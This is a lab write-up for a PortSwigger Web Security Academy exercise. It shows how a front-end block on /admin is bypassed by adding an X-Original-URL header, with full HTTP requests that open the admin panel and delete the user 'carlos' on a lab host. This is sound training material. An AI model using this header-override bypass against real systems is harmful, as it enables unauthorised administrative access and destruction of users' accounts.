---
title: "Bypassing URL Based Access Control | PortSwigger"
description: >-
  Bypassing URL Based Access Control notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: user-lock
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Bypassing URL Based Access Control

### URL-based Access Control Can Be Circumvented

{% embed URL="https://portswigger.net/web-security/access-control/lab-URL-based-access-control-can-be-circumvented" %}

In this exercise, the site has an administration panel located at **/admin**, officially blocked by a frontal filter that prevents external access. /
However, the back-end application uses a framework that recognizes the **X-Original-URL** header, thus bypassing the restriction.

<figure><img src="../../.gitbook/assets/{A7EE16C1-9554-4C45-AF00-1074A5C6D75A}.png" alt=""><figcaption></figcaption></figure>

#### **Analysis and Exploitation**

By attempting to access directly to **/admin**, access is denied. /
To bypass this filter, simply intercept a query (e.g. to the `/` root) and add the following header:

```http
X-Original-URL: /admin
```

Example of modified request:

```http
GET / HTTP/2
Host: 0adf00fa0339fdd982870b6700ac0038.web-security-academy.net
Cookie: session=zZPNq7xgRqmex89AnUMQRWEzngZl7ShX
X-Original-Url: /admin
```

The back-end server interprets this header and returns **200 OK**, giving access to the admin panel.

<figure><img src="../../.gitbook/assets/{8FE7CDD7-816E-47B7-9341-32307CEB2D1A}.png" alt=""><figcaption></figcaption></figure>

#### **Deletion of the User**

To remove the user **carlos**, a new query is forged by redirecting the internal URL with the same header:

```http
GET /?username=carlos HTTP/2
Host: 0adf00fa0339fdd982870b6700ac0038.web-security-academy.net
Cookie: session=zZPNq7xgRqmex89AnUMQRWEzngZl7ShX
X-Original-Url: /admin/delete
```

The deletion is then carried out successfully.
